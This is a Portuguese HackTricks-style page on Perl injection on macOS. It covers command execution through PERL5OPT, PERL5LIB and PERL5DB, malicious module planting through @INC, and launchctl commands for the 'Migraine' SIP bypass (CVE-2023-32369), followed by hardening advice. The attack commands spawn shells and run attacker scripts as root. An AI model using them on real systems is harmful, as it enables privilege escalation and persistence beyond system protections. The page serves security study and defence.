# <span class="translation-source-anchor" id="macos-perl-applications-injection"></span>Injeção em aplicativos Perl do macOS

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="via-perl5opt--perl5lib-env-variable"></span>Via variáveis de ambiente `PERL5OPT` e `PERL5LIB`

Usando a variável de ambiente **`PERL5OPT`** , é possível fazer o **Perl** executar comandos arbitrários ao iniciar o interpretador (até mesmo **antes** de a primeira linha do script de destino ser analisada).  
Por exemplo, crie este script:

```perl:test.pl
#!/usr/bin/perl
print "Hello from the Perl script!\n";
```

Agora **exporte a variável de ambiente** e execute o script **perl** :

```bash
export PERL5OPT='-Mwarnings;system("whoami")'
perl test.pl # This will execute "whoami"
```

Outra opção é criar um módulo Perl (por exemplo, `/tmp/pmod.pm`):

```perl:/tmp/pmod.pm
#!/usr/bin/perl
package pmod;
system('whoami');
1; # Modules must return a true value
```

Em seguida, use as variáveis de ambiente para que o módulo seja localizado e carregado automaticamente:

```bash
PERL5LIB=/tmp/ PERL5OPT=-Mpmod perl victim.pl
```

### <span class="translation-source-anchor" id="other-interesting-environment-variables"></span>Outras variáveis de ambiente interessantes

- **`PERL5DB`** – quando o interpretador é iniciado com a opção **`-d`** (depurador), o conteúdo de `PERL5DB` é executado como código Perl *dentro* do contexto do depurador.  
  Se você puder influenciar tanto o ambiente **quanto** as opções de linha de comando de um processo Perl privilegiado, poderá fazer algo como:
  
  ```bash
  export PERL5DB='system("/bin/zsh")'
  sudo perl -d /usr/bin/some_admin_script.pl   # will drop a shell before executing the script
  ```

- **`PERL5SHELL`** – no Windows, essa variável controla qual executável de shell o Perl usará quando precisar iniciar um shell. Ela é mencionada aqui apenas para fins de completude, pois não é relevante no macOS.

Embora `PERL5DB` exija a opção `-d`, é comum encontrar scripts de manutenção ou instalação executados como *root* com essa opção ativada para diagnóstico detalhado, tornando a variável um vetor válido de escalonamento de privilégios.

## <span class="translation-source-anchor" id="via-dependencies-inc-abuse"></span>Via dependências (abuso de @INC)

É possível listar o caminho de inclusão que o Perl pesquisará (**`@INC`**) executando:

```bash
perl -e 'print join("\n", @INC)'
```

A saída típica no macOS 13/14 é semelhante a:

```bash
/Library/Perl/5.30/darwin-thread-multi-2level
/Library/Perl/5.30
/Network/Library/Perl/5.30/darwin-thread-multi-2level
/Network/Library/Perl/5.30
/Library/Perl/Updates/5.30.3
/System/Library/Perl/5.30/darwin-thread-multi-2level
/System/Library/Perl/5.30
/System/Library/Perl/Extras/5.30/darwin-thread-multi-2level
/System/Library/Perl/Extras/5.30
```

Algumas das pastas retornadas nem sequer existem; no entanto, **`/Library/Perl/5.30`** existe, *não* é protegida pelo SIP e aparece *antes* das pastas protegidas pelo SIP. Portanto, se você puder gravar como *root* , poderá colocar um módulo malicioso (por exemplo, `File/Basename.pm`) que será carregado *preferencialmente* por qualquer script privilegiado que importe esse módulo.

> [!WARNING]
> Você ainda precisa de **root** para gravar dentro de `/Library/Perl`, e o macOS exibirá um aviso do **TCC** solicitando *Acesso total ao disco* para o processo que realiza a operação de gravação.

Por exemplo, se um script importar **`use File::Basename;`** , será possível criar `/Library/Perl/5.30/File/Basename.pm` contendo código controlado pelo atacante.

## <span class="translation-source-anchor" id="sip-bypass-via-migration-assistant-cve-2023-32369-migraine"></span>Contorno do SIP via Assistente de Migração (CVE-2023-32369 “Migraine”)

Em maio de 2023, a Microsoft divulgou a **CVE-2023-32369**, apelidada de **Migraine**, uma técnica pós-exploração que permite a um atacante *root* **contornar completamente a Proteção da Integridade do Sistema (SIP)**.  
O componente vulnerável é o **`systemmigrationd`**, um daemon com o direito **`com.apple.rootless.install.heritable`**. Qualquer processo filho iniciado por esse daemon herda o direito e, portanto, é executado **fora** das restrições do SIP.<sup>[[1]](#references)</sup>

Entre os processos filhos identificados pelos pesquisadores está o interpretador assinado pela Apple:<sup>[[1]](#references)</sup>

```
/usr/bin/perl /usr/libexec/migrateLocalKDC …
```

Como o Perl respeita `PERL5OPT` (e o Bash respeita `BASH_ENV`), envenenar o *ambiente* do daemon é suficiente para obter execução arbitrária em um contexto sem SIP:<sup>[[1]](#references)[[2]](#references)</sup>

```bash
# As root
launchctl setenv PERL5OPT '-Mwarnings;system("/private/tmp/migraine.sh")'

# Trigger a migration (or just wait – systemmigrationd will eventually spawn perl)
open -a "Migration Assistant.app"   # or programmatically invoke /System/Library/PrivateFrameworks/SystemMigration.framework/Resources/MigrationUtility
```

Quando `migrateLocalKDC` é executado, `/usr/bin/perl` é iniciado com o `PERL5OPT` malicioso e executa `/private/tmp/migraine.sh` *antes que o SIP seja reativado*. A partir desse script, você pode, por exemplo, copiar uma carga maliciosa para **`/System/Library/LaunchDaemons`** ou atribuir o atributo estendido `com.apple.rootless` para tornar um arquivo **impossível de apagar**.

A Apple corrigiu o problema no macOS **Ventura 13.4**, **Monterey 12.6.6** e **Big Sur 11.7.7**, mas sistemas mais antigos ou sem as atualizações continuam vulneráveis.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="hardening-recommendations"></span>Recomendações de segurança

1. **Limpe variáveis perigosas** – launchdaemons ou tarefas cron com privilégios devem ser iniciados em um ambiente limpo (`launchctl unsetenv PERL5OPT`, `env -i` etc.).
2. **Evite executar interpretadores como root** , a menos que seja estritamente necessário. Use binários compilados ou reduza os privilégios o quanto antes.
3. **Forneça scripts com `-T` (modo taint)** para que o Perl ignore `PERL5OPT` e outras opções inseguras quando a verificação taint estiver ativada.
4. **Mantenha o macOS atualizado** – “Migraine” está totalmente corrigido nas versões atuais.

## <span class="translation-source-anchor" id="references"></span>Referências

- [1] [Blog de Segurança da Microsoft – Nova vulnerabilidade no macOS, Migraine, pode contornar a Proteção da Integridade do Sistema (CVE-2023-32369)](https://www.microsoft.com/en-us/security/blog/2023/05/30/new-macos-vulnerability-migraine-could-bypass-system-integrity-protection/)
- [2] [Hackyboiz – macOS: Parte 1 - Contorno do SIP](https://hackyboiz.github.io/2025/05/11/clalxk/MacOS_SIP-Bypass_en/)

{{#include ../../../banners/hacktricks-training.md}}
